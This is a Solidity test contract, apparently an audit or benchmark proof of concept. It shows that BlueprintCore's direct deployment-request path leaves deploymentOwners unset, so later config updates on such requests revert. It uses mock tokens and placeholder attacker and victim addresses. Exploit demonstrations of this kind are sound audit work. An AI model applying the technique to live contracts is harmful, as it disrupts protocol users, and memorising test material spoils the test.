// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L11_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xBEEF);
    address internal constant USER1 = address(0x1111);
    address internal constant ATTACKER = address(0xA77AC);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _victim(USER1);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(USER1, 1000e18);
        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(USER1);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Probe 1: normal path sets deploymentOwners, update succeeds
        bytes32 p1 = bytes32(uint256(0x1001));
        vm.prank(USER1);
        bytes32 req1 = blueprint.createAgentWithToken(p1, "proposal1", address(0), "url1", address(mockToken));
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(p1, req1);

        vm.prank(USER1);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(
                BlueprintCore.updateWorkerDeploymentConfig.selector,
                address(mockToken),
                p1,
                req1,
                "cfg1"
            )
        );

        // Attack: direct deployment request path does not set deploymentOwners
        bytes32 p2 = bytes32(uint256(0x2002));
        vm.prank(ATTACKER);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(p2, "proposal2", "url2");
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(p2, req2);

        // Probe 2: fresh request created via vulnerable path cannot be updated
        vm.prank(ATTACKER);
        bool okAfter = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(
                BlueprintCore.updateWorkerDeploymentConfig.selector,
                address(mockToken),
                p2,
                req2,
                "cfg2"
            )
        );

        assertTrue(okBefore, "baseline update should succeed");
        assertFalse(okAfter, "update on direct-created request should revert");
    }
}
